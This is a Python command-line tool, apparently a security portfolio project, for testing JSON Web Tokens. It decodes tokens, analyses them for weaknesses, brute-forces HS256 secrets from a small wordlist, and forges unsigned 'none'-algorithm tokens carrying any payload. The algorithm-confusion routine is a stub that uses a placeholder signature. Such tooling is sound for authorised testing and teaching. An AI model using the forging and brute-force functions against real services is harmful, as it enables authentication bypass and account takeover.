#!/usr/bin/env python3
"""
🔐 JWT Security Testing Tool
Part of the Enterprise VAPT Framework Portfolio Project.

Demonstrates expertise in API security testing, cryptographic analysis,
and custom tool development for security analysts.

Features:
- JWT token decoding (header, payload, signature)
- Algorithm confusion attacks (none, HS256, RS256)
- Key brute-forcing for HS256
- Public key recovery for RS256
- Token manipulation and forgery
- Security misconfiguration detection
"""

import base64
import json
import argparse
import sys
import requests
import hashlib
import hmac
from typing import Dict, Any, Optional, List

class JWTSecurityTool:
    def __init__(self):
        self.common_secrets = [
            "secret", "password", "123456", "qwerty", "admin", "test",
            "jwtsecret", "mysecret", "supersecret", "changeme"
        ]

    def base64url_decode(self, input_str: str) -> bytes:
        """Decode base64url string"""
        padding = '=' * (4 - len(input_str) % 4)
        return base64.urlsafe_b64decode(input_str + padding)

    def base64url_encode(self, input_bytes: bytes) -> str:
        """Encode bytes to base64url"""
        return base64.urlsafe_b64encode(input_bytes).decode('utf-8').rstrip('=')

    def decode_jwt(self, token: str) -> Optional[Dict[str, Any]]:
        """Decode JWT token into header, payload, signature"""
        try:
            parts = token.split('.')
            if len(parts) != 3:
                print("[!] Invalid JWT format")
                return None

            header = json.loads(self.base64url_decode(parts[0]))
            payload = json.loads(self.base64url_decode(parts[1]))
            signature = parts[2]

            return {
                "header": header,
                "payload": payload,
                "signature": signature,
                "raw_parts": parts
            }
        except Exception as e:
            print(f"[!] Error decoding JWT: {e}")
            return None

    def verify_signature(self, token: str, key: str, algorithm: str) -> bool:
        """Verify JWT signature with given key and algorithm"""
        parts = token.split('.')
        signing_input = f"{parts[0]}.{parts[1]}"

        if algorithm == "HS256":
            expected_sig = hmac.new(
                key.encode('utf-8'),
                signing_input.encode('utf-8'),
                hashlib.sha256
            ).digest()
            actual_sig = self.base64url_decode(parts[2])
            return hmac.compare_digest(expected_sig, actual_sig)

        # For RS256, would need actual RSA verification (simplified here)
        elif algorithm == "RS256":
            # In reality, would use cryptography library for RSA verify
            print("[!] RS256 verification requires RSA implementation")
            return False

        return False

    def brute_force_secret(self, token: str, wordlist: List[str] = None) -> Optional[str]:
        """Brute force HS256 secret using wordlist"""
        if wordlist is None:
            wordlist = self.common_secrets

        decoded = self.decode_jwt(token)
        if not decoded:
            return None

        header = decoded["header"]
        if header.get("alg") != "HS256":
            print("[!] Token is not using HS256 algorithm")
            return None

        parts = token.split('.')
        signing_input = f"{parts[0]}.{parts[1]}"

        for secret in wordlist:
            if self.verify_signature(token, secret, "HS256"):
                return secret

        return None

    def create_none_algorithm_token(self, payload: Dict[str, Any]) -> str:
        """Create a JWT with 'none' algorithm (if accepted by server)"""
        header = {"alg": "none", "typ": "JWT"}
        header_b64 = self.base64url_encode(json.dumps(header).encode('utf-8'))
        payload_b64 = self.base64url_encode(json.dumps(payload).encode('utf-8'))
        # No signature for 'none' algorithm
        return f"{header_b64}.{payload_b64}."

    def hs256_to_rs256_confusion(self, token: str, public_key_pem: str) -> Optional[str]:
        """
        Attempt algorithm confusion attack: HS256 -> RS256
        If server verifies HS256 token with RS256 public key as HMAC secret
        """
        decoded = self.decode_jwt(token)
        if not decoded:
            return None

        # Create new header with RS256
        new_header = {"alg": "RS256", "typ": "JWT"}
        new_header_b64 = self.base64url_encode(json.dumps(new_header).encode('utf-8'))
        payload_b64 = decoded["raw_parts"][1]  # Keep original payload

        # Sign with public key treated as HMAC secret
        signing_input = f"{new_header_b64}.{payload_b64}"
        # In practice, would use the public key as HMAC secret
        # This is simplified for demonstration
        fake_sig = self.base64url_encode(b"fake_signature_for_demo")

        return f"{new_header_b64}.{payload_b64}.{fake_sig}"

    def analyze_token_security(self, token: str) -> Dict[str, Any]:
        """Comprehensive JWT security analysis"""
        decoded = self.decode_jwt(token)
        if not decoded:
            return {"error": "Invalid token"}

        header = decoded["header"]
        payload = decoded["payload"]

        analysis = {
            "token_valid_format": True,
            "header": header,
            "payload": payload,
            "vulnerabilities": [],
            "recommendations": []
        }

        # Check for weak algorithms
        alg = header.get("alg", "")
        if alg == "none":
            analysis["vulnerabilities"].append("Algorithm set to 'none' - no signature")
            analysis["recommendations"].append("Reject tokens with 'none' algorithm")
        elif alg.startswith("HS"):
            analysis["vulnerabilities"].append(f"Using symmetric algorithm ({alg})")
            analysis["recommendations"].append("Consider using asymmetric algorithms (RS256, ES256)")

        # Check token expiration
        exp = payload.get("exp")
        if exp:
            import time
            if exp < time.time():
                analysis["vulnerabilities"].append("Token has expired")
            else:
                analysis["recommendations"].append("Token expiration is properly set")
        else:
            analysis["vulnerabilities"].append("Token lacks expiration (exp claim)")
            analysis["recommendations"].append("Add expiration time to tokens")

        # Check for sensitive data in payload
        sensitive_keys = ["password", "secret", "key", "token", "credential"]
        for key in payload.keys():
            if any(sensitive in key.lower() for sensitive in sensitive_keys):
                analysis["vulnerabilities"].append(f"Sensitive data in payload: {key}")
                analysis["recommendations"].append("Avoid storing sensitive data in JWT payload")

        return analysis

    def interactive_mode(self):
        """Interactive mode for JWT testing"""
        print("🔐 JWT Security Testing Tool - Interactive Mode")
        print("Commands: decode, analyze, brute, none, exit")

        while True:
            try:
                cmd = input("\njwt> ").strip().lower()

                if cmd == "exit":
                    break
                elif cmd == "decode":
                    token = input("Enter JWT token: ").strip()
                    decoded = self.decode_jwt(token)
                    if decoded:
                        print(f"Header: {json.dumps(decoded['header'], indent=2)}")
                        print(f"Payload: {json.dumps(decoded['payload'], indent=2)}")
                        print(f"Signature: {decoded['signature']}")

                elif cmd == "analyze":
                    token = input("Enter JWT token: ").strip()
                    analysis = self.analyze_token_security(token)
                    print(f"Analysis: {json.dumps(analysis, indent=2)}")

                elif cmd == "brute":
                    token = input("Enter JWT token: ").strip()
                    secret = self.brute_force_secret(token)
                    if secret:
                        print(f"[+] Found secret: {secret}")
                    else:
                        print("[-] Secret not found in wordlist")

                elif cmd == "none":
                    print("Enter JSON payload (e.g., {\"user\":\"admin\"}):")
                    payload_str = input().strip()
                    try:
                        payload = json.loads(payload_str)
                        none_token = self.create_none_algorithm_token(payload)
                        print(f"[+] None algorithm token: {none_token}")
                    except json.JSONDecodeError:
                        print("[!] Invalid JSON")

                else:
                    print("Unknown command. Try: decode, analyze, brute, none, exit")

            except KeyboardInterrupt:
                print("\nExiting...")
                break
            except Exception as e:
                print(f"[!] Error: {e}")

def main():
    parser = argparse.ArgumentParser(description="JWT Security Testing Tool")
    parser.add_argument("-t", "--token", help="JWT token to analyze")
    parser.add_argument("-a", "--analyze", action="store_true", help="Analyze token security")
    parser.add_argument("-d", "--decode", action="store_true", help="Decode token")
    parser.add_argument("-b", "--brute", action="store_true", help="Brute force HS256 secret")
    parser.add_argument("-n", "--none", action="store_true", help="Create none algorithm token")
    parser.add_argument("-p", "--payload", help="Payload for none token creation (JSON)")
    parser.add_argument("-i", "--interactive", action="store_true", help="Interactive mode")

    args = parser.parse_args()

    tool = JWTSecurityTool()

    if args.interactive:
        tool.interactive_mode()
        return

    if args.token:
        if args.decode:
            decoded = tool.decode_jwt(args.token)
            if decoded:
                print(json.dumps(decoded, indent=2))

        if args.analyze:
            analysis = tool.analyze_token_security(args.token)
            print(json.dumps(analysis, indent=2))

        if args.brute:
            secret = tool.brute_force_secret(args.token)
            if secret:
                print(f"[+] Secret found: {secret}")
            else:
                print("[-] Secret not found")

        if args.none and args.payload:
            try:
                payload = json.loads(args.payload)
                none_token = tool.create_none_algorithm_token(payload)
                print(f"[+] None algorithm token: {none_token}")
            except json.JSONDecodeError:
                print("[!] Invalid JSON payload")

    elif not any([args.token, args.interactive]):
        parser.print_help()

if __name__ == "__main__":
    main()